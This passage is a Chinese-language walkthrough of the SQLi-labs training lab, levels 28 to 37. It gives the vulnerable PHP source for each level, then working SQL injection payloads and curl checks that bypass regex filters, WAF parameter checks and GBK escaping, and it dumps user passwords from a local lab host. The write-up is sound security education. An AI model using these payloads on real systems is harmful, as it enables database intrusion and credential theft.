$id= preg_replace('/union\s+select/i',"", $id);     // 漏洞行：只匹配「union + 空白 + select」连写
$sql="SELECT * FROM users WHERE id=('$id') LIMIT 0,1";
```

**3. 漏洞核心原因**

正则要求 `union` 后面紧跟空白再跟 `select`。我在中间插一个 `all` 写成 `union all select`，或者用双写 `ununion selection select`（删一次后正好还原），正则就匹配不上了。注释符被删，末尾用 `and ('1'='1` 配平那层括号。

**4. 最终 Payload & 复现步骤**

```text
?id=0')%0bunion%0ball%0bselect%0b1,2,3%0band%0b('1'='1
?id=0')%0bunion%0ball%0bselect%0b1,database(),3%0band%0b('1'='1
?id=0')%0bununion%0bselection%0bselect%0b1,2,3%0band%0b('1'='1
?id=0')%0bunion%0ball%0bselect%0b1,group_concat(schema_name),3%0bfrom%0binformation_schema.schemata%0bwhere%0b('1'='1
?id=0')%0bunion%0ball%0bselect%0b1,group_concat(table_name),3%0bfrom%0binformation_schema.tables%0bwhere%0btable_schema='security'%0band%0b('1'='1
?id=0')%0bunion%0ball%0bselect%0b1,group_concat(column_name),3%0bfrom%0binformation_schema.columns%0bwhere%0btable_name='users'%0band%0btable_schema='security'%0band%0b('1'='1
?id=0')%0bunion%0ball%0bselect%0b1,group_concat(username),group_concat(password)%0bfrom%0bsecurity.users%0bwhere%0b('1'='1
```

成功现象：`Your Login name:security`、`emails,referers,uagents,users`、`id,username,password`、`Dumb,Angelina,...` 全出。

![image-20261227205713923](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227205713923.png)

> `union all select` 与嵌套双写的思路参考了 [SQLi-LABS通关攻略【26-30关】/ CSDN](https://blog.csdn.net/qq_65852138/article/details/141527701)、[sqli-lab靶场学习八 Less26-28 / JAY.LIN](https://tech-blogs.web.app/2025-03-12-146082278/)。

**我这边怎么验的**

```bash
curl -s "http://sql/Less-28/?id=0%27%29%0bunion%0ball%0bselect%0b1,database(),3%0band%0b%28%271%27=%271" | grep -o "Your Login name:[^<]*"
```

![image-20261227205744986](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227205744986.png)

**在浏览器里怎么操作**

地址栏 `http://sql/Less-28/?id=0')%0bunion%0ball%0bselect%0b1,database(),3%0band%0b('1'='1`。`%0b` 是垂直制表符，地址栏里直接写这三个字符；HackBar 里别让它把 `%0b` 解成普通空格，解成空格就又被 `union\s+select` 抓到了。

**5. 本关复盘 & 踩坑记录**

我第一版写的是 `union%0bselect`（没插 `all`），结果 `\s+` 把 `%0b` 当空白，`union select` 又被整段删掉。后来才想明白：**绕「整体匹配」要在中间插东西，不是换空白符**。另外 `('1'='1` 这个配平我试了好几次才把括号数对，闭合是 `')` 时末尾要留一个 `(` 给源码的 `)`。

---

### 第 28a 关：过滤更少，其余同 28 关

**1. 初见页面 & 初步判断**

blacklist 里前面几行 `preg_replace` 全被注释掉了，只剩一条 `/union\s+select/i`。所以注释符、空格其实都能用，只是 `union select` 连写仍被删。

**2. 源码审计**

```php
//$id= preg_replace('/[\/\*]/',"", $id);      // 全注释掉了
...
$id= preg_replace('/union\s+select/i',"", $id);   // 只剩这一条
$sql="SELECT * FROM users WHERE id=('$id') LIMIT 0,1";
```

**3. 漏洞核心原因**

同 28 关，但限制更松，`union all select` 一样能过，甚至直接用 `--+` 注释都行。

**4. 最终 Payload & 复现步骤**

```text
?id=0')%0bunion%0ball%0bselect%0b1,2,3%0band%0b('1'='1
?id=0')%0bunion%0ball%0bselect%0b1,database(),3%0band%0b('1'='1
?id=0') union all select 1,group_concat(schema_name),3 from information_schema.schemata--+
?id=0') union all select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security'--+
?id=0') union all select 1,group_concat(column_name),3 from information_schema.columns where table_name='users' and table_schema='security'--+
?id=0') union all select 1,group_concat(username),group_concat(password) from security.users--+
```

**我这边怎么验的**

```bash
curl -s "http://sql/Less-28a/?id=0%27%29%0bunion%0ball%0bselect%0b1,database(),3%0band%0b%28%271%27=%271" | grep -o "Your Login name:[^<]*"
```

**在浏览器里怎么操作**

地址栏 `http://sql/Less-28a/?id=0') union all select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+`。这关连注释符都没拦，是本篇里最省心的一关之一。

**5. 本关复盘 & 踩坑记录**

28 / 28a 的差别提醒我：别被标题里的「Trick with SELECT & UNION」吓住，先读 blacklist 里哪几行是真生效的，注释掉的不算数。

---

### 第 29 关：WAF 只查第一个 id，HTTP 参数污染

**1. 初见页面 & 初步判断**

标题写着 `Protection with WAF`，页面还把 `The Query String you input is:` 打出来。我直接 `?id=1' union select...` 被跳到 `hacked.php`，啥也没有。翻了下目录发现有个 `login.php`，WAF 逻辑在那儿。

**2. 源码审计**

```php
// login.php
$qs = $_SERVER['QUERY_STRING'];
$id1=java_implimentation($qs);        // 取 query string 里第一个 id= 的值
$id=$_GET['id'];                       // PHP 对同名参数取最后一个
whitelist($id1);                       // 只检查 $id1
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";   // 用的是 $id，漏洞行
...
function whitelist($input){
  $match = preg_match("/^\d+$/", $input);
  if(!$match) header('Location: hacked.php');   // 不是纯数字就踢走
}
function java_implimentation($query_string){
  $qs_array= explode("&",$query_string);
  foreach($qs_array as $value){
    if(substr($value,0,2)=="id") return substr($value,3,30);   // 只返回第一个 id 的值
  }
}
```

**3. 漏洞核心原因**

WAF 从原始 `QUERY_STRING` 里手工切出**第一个** `id` 做数字白名单，而 PHP 的 `$_GET['id']` 拿到的是**最后一个**同名参数。两者看的不是同一个值，我只要写两个 `id`，第一个填纯数字骗过 WAF，第二个放注入串。

页面底部那句 `Reference: AppsecEU09_CarettoniDiPaola_v0.8.pdf` 也点明了这考的是 HTTP 参数污染（HPP）。

**4. 最终 Payload & 复现步骤**

```text
?id=1&id=-1' union select 1,2,3%23
?id=1&id=-1' union select 1,database(),version()%23
?id=1&id=-1' union select 1,user(),@@datadir%23
?id=1&id=-1' union select 1,2,group_concat(schema_name) from information_schema.schemata%23
?id=1&id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'%23
?id=1&id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'%23
?id=1&id=-1' union select 1,group_concat(username),group_concat(password) from security.users%23
```

成功现象：`Your Login name:security / Your Password:5.7.26`，以及 `emails,referers,uagents,users`、`Dumb,Angelina,...`。注意入口是 `Less-29/login.php`，直接打 `index.php` 是没 WAF 的普通注入点。

![image-20261227210124166](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227210124166.png)

**我这边怎么验的**

```bash
curl -s "http://sql/Less-29/login.php?id=1&id=-1%27%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
# Your Login name:security
```

空格我编成 `%20`，不然 URL 里裸空格会让请求发不出去。

![image-20261227210146561](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227210146561.png)

**在浏览器里怎么操作**

地址栏直接敲 `http://sql/Less-29/login.php?id=1&id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+`。关键是**两个 id 都要写**，第一个一定是纯数字。Burp Repeater 里改更清楚，能一眼看到 `GET /Less-29/login.php?id=1&id=-1'...` 这整串。

> HPP 的成因参考了 [sqli-labs 21-30 Write Up / 0n0.fun](http://0n0.fun/post/2018/05/sqli-labs-21-30-write-up) 与 [SQLi-LABS通关攻略【26-30关】/ CSDN](https://blog.csdn.net/qq_65852138/article/details/141527701)。

**5. 本关复盘 & 踩坑记录**

坑是「WAF 在哪个文件」：我一开始对着 `index.php` 猛试，那文件根本没 WAF，白忙活。另一个坑是忘了把空格编码，curl 直接报 control character。以后遇到「标题说有防护但页面没反应」，先翻目录找别的 php 文件。

---

### 第 30 关：HPP + 双引号闭合

**1. 初见页面 & 初步判断**

同样的 WAF，只是 `$id` 被双引号重新包了一遍。

**2. 源码审计**

```php
$id = '"' .$id. '"';
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";    // 拼进去是 id="..."
```

**3. 漏洞核心原因**

HPP 绕过不变，闭合串换成 `"`。

**4. 最终 Payload & 复现步骤**

```text
?id=1&id=-1" union select 1,2,3%23
?id=1&id=-1" union select 1,database(),version()%23
?id=1&id=-1" union select 1,user(),@@datadir%23
?id=1&id=-1" union select 1,2,group_concat(schema_name) from information_schema.schemata%23
?id=1&id=-1" union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'%23
?id=1&id=-1" union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'%23
?id=1&id=-1" union select 1,group_concat(username),group_concat(password) from security.users%23
```

**我这边怎么验的**

```bash
curl -s "http://sql/Less-30/login.php?id=1&id=-1%22%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
```

**在浏览器里怎么操作**

`http://sql/Less-30/login.php?id=1&id=-1" union select 1,2,3--+`。第一个 id 保持 `1`。

**5. 本关复盘 & 踩坑记录**

29、30、31 是三胞胎，只换闭合。我打完 29 就把 payload 存成模板，后两关只改引号和括号，几分钟过掉。

---

### 第 31 关：HPP + 双引号加括号

**1. 初见页面 & 初步判断**

WAF 同上，闭合是 `")`。

**2. 源码审计**

```php
$id = '"'.$id.'"';
$sql="SELECT * FROM users WHERE id= ($id) LIMIT 0,1";    // id= ("...")
```

**3. 漏洞核心原因**

HPP 绕过 + `")` 闭合。

**4. 最终 Payload & 复现步骤**

```text
?id=1&id=-1") union select 1,2,3%23
?id=1&id=-1") union select 1,database(),version()%23
?id=1&id=-1") union select 1,user(),@@datadir%23
?id=1&id=-1") union select 1,2,group_concat(schema_name) from information_schema.schemata%23
?id=1&id=-1") union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'%23
?id=1&id=-1") union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'%23
?id=1&id=-1") union select 1,group_concat(username),group_concat(password) from security.users%23
```

**我这边怎么验的**

```bash
curl -s "http://sql/Less-31/login.php?id=1&id=-1%22%29%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
```

**在浏览器里怎么操作**

`http://sql/Less-31/login.php?id=1&id=-1") union select 1,2,3--+`。

**5. 本关复盘 & 踩坑记录**

三关收尾。HPP 这个手法本身不复杂，难的是意识到「WAF 读的和程序读的不是同一个值」。以后看到手工 `explode("&", $qs)` 这类自己解析 query string 的代码，八成有参数污染的空间。

---

### 第 32 关：宽字节绕过 addslashes（GET）

**1. 初见页面 & 初步判断**

`?id=1'` 不报错，页面底部 `Hint: The Query String you input is escaped as : 1\'` 把我输的东西原样打出来了——单引号前面被加了个反斜杠。看到 `SET NAMES gbk` 我就知道这关考宽字节。

**2. 源码审计**

```php
function check_addslashes($string){
  $string = preg_replace('/'. preg_quote('\\') .'/', "\\\\\\", $string);
  $string = preg_replace('/\'/i', '\\\'', $string);      // 给单引号加反斜杠
  $string = preg_replace('/\"/', "\\\"", $string);
  return $string;
}
$id=check_addslashes($_GET['id']);
mysql_query("SET NAMES gbk");                            // 关键：连接用 GBK
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

**3. 漏洞核心原因**

`addslashes` 把 `'` 变成 `\'`，反斜杠的编码是 `%5c`。我在前面塞一个 `%df`（大于 0x80 的字节），GBK 会把 `%df%5c` 当成一个汉字吃掉，剩下那个 `'` 就孤零零地留在 SQL 里，引号成功闭合。这是字符集不一致造成的经典问题：PHP 按单字节转义，MySQL 按双字节解析。

**4. 最终 Payload & 复现步骤**

```text
?id=-1%df' union select 1,2,3--+
?id=-1%df' union select 1,database(),version()--+
?id=-1%df' union select 1,user(),@@datadir--+
?id=-1%df' union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1%df' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
?id=-1%df' union select 1,2,group_concat(column_name) from information_schema.columns where table_name=0x7573657273 and table_schema=database()--+
?id=-1%df' union select 1,group_concat(username),group_concat(password) from users--+
```

有个细节：payload 里凡是写字符串常量的地方（`'security'`、`'users'`）都会被转义，所以库名用 `database()`、表名用十六进制 `0x7573657273` 来避开单引号。成功现象：`Your Login name:security`、`emails,referers,uagents,users`、`id,username,password`、`Dumb,Angelina,...` 全出。

![image-20261227210510789](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227210510789.png)

> 宽字节原理与十六进制表名的写法参考了 [SQLi-Labs:Less32-Less37 / 博客园 ApricityJ](https://www.cnblogs.com/ApricityJ/p/13225520.html)、[宽字节注入 / 51CTO](https://blog.51cto.com/u_15127603/4520010)。

**我这边怎么验的**

```bash
curl -s "http://sql/Less-32/?id=-1%df%27%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
# Your Login name:security
```

脚本里我用 `quote_from_bytes(..., 'latin-1')` 保证 `%df` 是**一个字节**而不是被 UTF-8 编成两个字节，这点很关键。

**在浏览器里怎么操作**

地址栏 `http://sql/Less-32/?id=-1%df' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+`。`%df` 三个字符照写，别在 HackBar 里点 URL Decode，那会把它变成不可见字符。页面底部 `Hint` 会显示转义后的样子，看到 `1運\'` 这种带汉字的就说明反斜杠被吃掉了。

**5. 本关复盘 & 踩坑记录**

坑是「字符串常量里的引号也会被转义」：我第一版写了 `table_schema='security'`，结果引号全被加反斜杠，语句报错。改成 `database()` 和 `0x7573657273` 才顺。以后宽字节关注入，尽量别在 payload 里写带引号的字符串。

---

### 第 33 关：换成 addslashes()，payload 不变

**1. 初见页面 & 初步判断**

`Hint` 一样显示转义后的输入，源码里换了函数。

**2. 源码审计**

```php
function check_addslashes($string){ $string= addslashes($string); return $string; }
$id=check_addslashes($_GET['id']);
mysql_query("SET NAMES gbk");
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

**3. 漏洞核心原因**

`addslashes()` 和 32 关的手写 `preg_replace` 效果一样，`' → \'`，GBK 宽字节照样能吃掉 `%5c`。

**4. 最终 Payload & 复现步骤**

```text
?id=-1%df' union select 1,2,3--+
?id=-1%df' union select 1,database(),version()--+
?id=-1%df' union select 1,user(),@@datadir--+
?id=-1%df' union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1%df' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
?id=-1%df' union select 1,2,group_concat(column_name) from information_schema.columns where table_name=0x7573657273 and table_schema=database()--+
?id=-1%df' union select 1,group_concat(username),group_concat(password) from users--+
```

![image-20261227210551546](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227210551546.png)

**我这边怎么验的**

```bash
curl -s "http://sql/Less-33/?id=-1%df%27%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
```

**在浏览器里怎么操作**

和 32 关一字不差，地址栏 `http://sql/Less-33/?id=-1%df' union select 1,database(),version()--+`。

**5. 本关复盘 & 踩坑记录**

32 / 33 是一对，函数换了但绕过没变。我把它们记成「只要连接是 GBK，任何按单字节加反斜杠的转义都能被 `%df` 吃掉」。

---

### 第 34 关：POST 宽字节，表单里不能直接输 %df

**1. 初见页面 & 初步判断**

登录框 + addslashes + `SET NAMES gbk`。我在用户名框里老老实实敲 `adm%df' union select 1,database()#`，页面把 `%df` 原样打印出来，注入完全没生效。

**2. 源码审计**

```php
$uname1=$_POST['uname'];  $passwd1=$_POST['passwd'];
$uname = addslashes($uname1);   $passwd= addslashes($passwd1);
mysql_query("SET NAMES gbk");
@$sql="SELECT username, password FROM users WHERE username='$uname' and password='$passwd' LIMIT 0,1";
```

**3. 漏洞核心原因**

问题不在代码，在**表单的编码**：浏览器把表单值做 urlencoded 提交，我在框里输的字面 `%df` 会被编成 `%25df`，PHP 解出来是三个字符 `%`、`d`、`f`，不是那个 0xdf 字节。要生效，得让请求体里躺的是 `%df`（解码后变成 0xdf）或者直接是原始字节 0xdf。

**4. 最终 Payload & 复现步骤**

```text
# 请求体里 uname= 的值（已编码形式，PHP 解出来才是 0xdf + '）
uname=adm%df%27%20union%20select%201,database()%23        passwd=admin
uname=adm%df%27%20union%20select%201,group_concat(schema_name)%20from%20information_schema.schemata%23
uname=adm%df%27%20union%20select%201,group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=database()%23
uname=adm%df%27%20union%20select%201,group_concat(column_name)%20from%20information_schema.columns%20where%20table_name=0x7573657273%23
uname=adm%df%27%20union%20select%20group_concat(username),group_concat(password)%20from%20users%23
```

注意这关是 **2 列**查询，别写三列。成功现象：`Your Login name:1 / Your Password:security`（第 2 位是回显位），以及 `emails,referers,uagents,users`、`id,username,password`、`Dumb,Angelina,...`。

![image-20261227210958675](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227210958675.png)

> POST 里要发原始字节而非字面 `%df` 这点，参考了 [宽字节注入 / 51CTO](https://blog.51cto.com/u_15127603/4520010) 与 [SQL注入详解 32-37关 / CSDN](https://blog.csdn.net/weixin_45744814/article/details/120657452)。

**我这边怎么验的**

```bash
curl -s -X POST "http://sql/Less-34/" \
  --data-binary 'uname=adm%df%27%20union%20select%201,database()%23&passwd=admin&submit=Submit' \
  | grep -o "Your Password:[^<]*"
# Your Password:security
```

我用 `--data-binary` 直接发已编码的字节，不让 curl 再加工一次。

![image-20261227211022222](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227211022222.png)

**在浏览器里怎么操作**

这关**别在表单框里输** `%df`。最稳的是 Burp：随便提交一次，在 Repeater 里把 body 里 `uname=adm` 后面那段手工改成 `%df%27%20union%20select%201,database()%23`，保持 `Content-Type: application/x-www-form-urlencoded`，Go 之后看响应。或者用 HackBar 的 Post data 框直接粘上面那条完整 body（HackBar 不会对你粘进去的 `%df` 二次编码）。F12 的 Console 里 `fetch()` 自己拼 body 也行。

**5. 本关复盘 & 踩坑记录**

这是本篇我卡第二久的关：一直以为 payload 写错了，其实是表单把 `%` 又编了一层。以后遇到「GET 宽字节能过、POST 过不了」，先怀疑请求体被二次编码，去 Burp 里看一眼原始字节最省事。

---

### 第 35 关：数字型，addslashes 形同虚设

**1. 初见页面 & 初步判断**

`Hint` 显示转义，但 SQL 里 `id=$id` 是数字型，压根不用引号。我一开始照 32 关加了 `%df'`，反而报错。

**2. 源码审计**

```php
function check_addslashes($string){ $string = addslashes($string); return $string; }
$id=check_addslashes($_GET['id']);
mysql_query("SET NAMES gbk");
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";   // 没有引号，转义没意义
```

**3. 漏洞核心原因**

数字型注入不需要闭合引号，`addslashes` 转义的是引号，对 `union select` 这些字符一个都没动。所以直接上联合查询就行；反过来，**payload 里别写引号**，写了会被转义成 `\'`，语句反而坏掉。

**4. 最终 Payload & 复现步骤**

```sql
?id=-1 union select 1,2,3--+
?id=-1 union select 1,database(),version()--+
?id=-1 union select 1,user(),@@datadir--+
?id=-1 union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1 union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
?id=-1 union select 1,2,group_concat(column_name) from information_schema.columns where table_name=0x7573657273 and table_schema=database()--+
?id=-1 union select 1,group_concat(username),group_concat(password) from security.users--+
```

我实测 `table_schema='security'` 那条会报 `\'` 语法错，换成 `database()` 和十六进制表名就通了。成功现象：`security / 5.7.26`、`information_schema,aa,...`、`Dumb,Angelina,...`。

![image-20261227211149305](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227211149305.png)

**我这边怎么验的**

```bash
curl -s "http://sql/Less-35/?id=-1%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
```

**在浏览器里怎么操作**

地址栏 `http://sql/Less-35/?id=-1 union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+`。这关连 `%df` 都不用，最简单。

**5. 本关复盘 & 踩坑记录**

坑是「惯性」：前四关都在用 `%df'`，到这里还在加，结果引号被转义坏事。以后先判断是不是数字型——数字型下所有转义函数都白搭，但 payload 里也千万别带引号。

---

### 第 36 关：mysql_real_escape_string 也挡不住 GBK

**1. 初见页面 & 初步判断**

`Hint` 显示被转义，源码里换成了 `mysql_real_escape_string()`——比 `addslashes` 更「正规」的函数。

**2. 源码审计**

```php
function check_quotes($string){ $string= mysql_real_escape_string($string); return $string; }
$id=check_quotes($_GET['id']);
mysql_query("SET NAMES gbk");                 // 注意：用的是 SET NAMES，不是 mysql_set_charset
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

**3. 漏洞核心原因**

`mysql_real_escape_string()` 会按**连接字符集**判断哪些字节需要转义，但这里字符集是用 `SET NAMES gbk` 这条 SQL 改的，PHP 客户端那侧并不知道，仍按默认单字节处理。于是它照样给 `'` 加一个 `%5c`，GBK 一吃，`'` 又逃逸了。

**4. 最终 Payload & 复现步骤**

```text
?id=-1%df' union select 1,2,3--+
?id=-1%df' union select 1,database(),version()--+
?id=-1%df' union select 1,user(),@@datadir--+
?id=-1%df' union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1%df' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
?id=-1%df' union select 1,2,group_concat(column_name) from information_schema.columns where table_name=0x7573657273 and table_schema=database()--+
?id=-1%df' union select 1,group_concat(username),group_concat(password) from users--+
```

![image-20261227211243990](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227211243990.png)

**我这边怎么验的**

```bash
curl -s "http://sql/Less-36/?id=-1%df%27%20union%20select%201,database(),version()%23" | grep -o "Your Login name:[^<]*"
```

![image-20261227211311117](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227211311117.png)

**在浏览器里怎么操作**

地址栏 `http://sql/Less-36/?id=-1%df' union select 1,database(),version()--+`，和 32 关一模一样。

**5. 本关复盘 & 踩坑记录**

这关让我记住一件事：转义函数不是万能的，**字符集得用 `mysql_set_charset()` 这类 API 正确设置**，光执行一句 `SET NAMES gbk` 客户端并不知情。防御侧的这点比绕过本身更值得记。

> 关于 `SET NAMES gbk` 与转义函数配合的缺陷，参考了 [sql-labs靶场 32-65 / Putdownd's Blog](https://futalk.github.io/archives/f6a7800a.html)。

---

### 第 37 关：POST 宽字节 + mysql_real_escape_string

**1. 初见页面 & 初步判断**

34 关和 36 关的合体：POST 表单、两列查询、转义函数换成 `mysql_real_escape_string`、连接还是 GBK。

**2. 源码审计**

```php
$uname = mysql_real_escape_string($uname1);
$passwd= mysql_real_escape_string($passwd1);
mysql_query("SET NAMES gbk");
@$sql="SELECT username, password FROM users WHERE username='$uname' and password='$passwd' LIMIT 0,1";
```

**3. 漏洞核心原因**

两个坑叠一起：一是 34 关的 POST 原始字节问题，二是 36 关的字符集问题。解法也叠一起：请求体里发 `%df`，注入串里避开引号。

**4. 最终 Payload & 复现步骤**

```text
uname=adm%df%27%20union%20select%201,database()%23       passwd=admin   → Your Password:security
uname=adm%df%27%20union%20select%201,group_concat(schema_name)%20from%20information_schema.schemata%23
uname=adm%df%27%20union%20select%201,group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=database()%23
uname=adm%df%27%20union%20select%201,group_concat(column_name)%20from%20information_schema.columns%20where%20table_name=0x7573657273%23
uname=adm%df%27%20union%20select%20group_concat(username),group_concat(password)%20from%20users%23
```

![image-20261227211448718](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261227211448718.png)

**我这边怎么验的**

```bash
curl -s -X POST "http://sql/Less-37/" \
  --data-binary 'uname=adm%df%27%20union%20select%201,database()%23&passwd=admin&submit=Submit' \
  | grep -o "Your Password:[^<]*"
```

**在浏览器里怎么操作**

和 34 关一样走 Burp Repeater：把 `uname=adm` 后面改成 `%df%27%20union%20select%201,database()%23`，`passwd=admin` 保持不变，Go 之后看 `Your Password:security`。表单框里直接输 `%df` 依旧无效。

**5. 本关复盘 & 踩坑记录**

收尾关，把 34 和 36 两个教训各用了一次。整组宽字节关（32~37）打下来，我的检查清单变成三条：连接是不是 GBK、转义是按单字节还是按连接字符集、入口是 GET 还是 POST（POST 要发原始字节）。

---

## 整体通关总结（进阶篇）

第二页这十几关，本质上是在跟「黑名单」打交道，我把踩过的坑归成几类：

- **只替换一次的过滤**：`or`、`and`、`union select` 被删一次就完事，双写（`infoorrmation_schema`、`aandnd`、`ununion selection select`）能还原。判断标准是看 `preg_replace` 有没有循环或递归，以及是不是 `/i`。
- **穷举式大小写黑名单**：列了 `union / UNION / Union` 就漏了 `uNion`。以后看到一串 `preg_replace` 列大小写，先试混合大小写。
- **删空格和注释符**：不一定非要找 `%a0` `%0b` 当空格，改成全括号写法（`select(...)from(...)where(...)`）或自己把引号配平（`and '1'='1`）往往更稳；别用 `-1`，减号也会被 `/[--]/` 吃掉。
- **字符集不一致**：GBK + 按单字节转义 = `%df'` 吃掉反斜杠。防御侧要用 `mysql_set_charset()`，不能只 `SET NAMES gbk`。POST 场景还得注意请求体别被二次编码。
- **防护和程序读的不是同一个值**：29~31 的 HPP、24 的二次注入，都是「检查发生在 A 处、使用发生在 B 处」。审代码时我现在会专门盯变量从哪来、中途被谁改过、最后进了哪条 SQL。

环境上的实情也如实记一下：第 24 关注入把 admin 密码真改了、注册了 `admin'#` 账号，我查库核对后立刻改回 `admin` 并删掉测试账号；第 26 关的 `%a0` / `%0b` 空格替代在本机 PHP 下仍被 `[\s]` 吃掉，最后靠全括号报错注入打通；第 34、37 关必须在请求体里发 `%df` 原始字节，表单框里输字面 `%df` 一律无效。全部测试数据和改动最后都恢复了原样。

接下来第三篇是堆叠注入和 `ORDER BY` 注入——那里开始能一次执行多条 SQL，破坏性比这篇大，我会用「插一条测试账号、验证、再删掉」的方式来做，不碰原有数据。

## 本篇参考资料

- [SQLi-LABS通关攻略【26-30关】/ CSDN](https://blog.csdn.net/qq_65852138/article/details/141527701)（25~28 关双写、大小写混合、HPP 的解题思路）
- [sqli-labs 21-30 Write Up / 0n0.fun](http://0n0.fun/post/2018/05/sqli-labs-21-30-write-up)（23~30 关闭合与 HPP 成因）
- [Sqlilabs通关笔记(25-28)绕过注入 / bbkali](https://bbkali.github.io/2020/01/07/Sqlilabs通关笔记(25-28)绕过注入/)（空格/注释被删时的括号与编码替代）
- [sqli-lab靶场学习八 Less26-28 / JAY.LIN](https://tech-blogs.web.app/2025-03-12-146082278/)（`SELSELECTECT`、`limit` 逐条取长数据的写法）
- [SQLi-Labs:Less32-Less37 / 博客园 ApricityJ](https://www.cnblogs.com/ApricityJ/p/13225520.html)、[宽字节注入 / 51CTO](https://blog.51cto.com/u_15127603/4520010)、[SQL注入详解 32-37关 / CSDN](https://blog.csdn.net/weixin_45744814/article/details/120657452)、[sql-labs靶场 32-65 / Putdownd's Blog](https://futalk.github.io/archives/f6a7800a.html)（宽字节原理、十六进制表名、POST 原始字节）

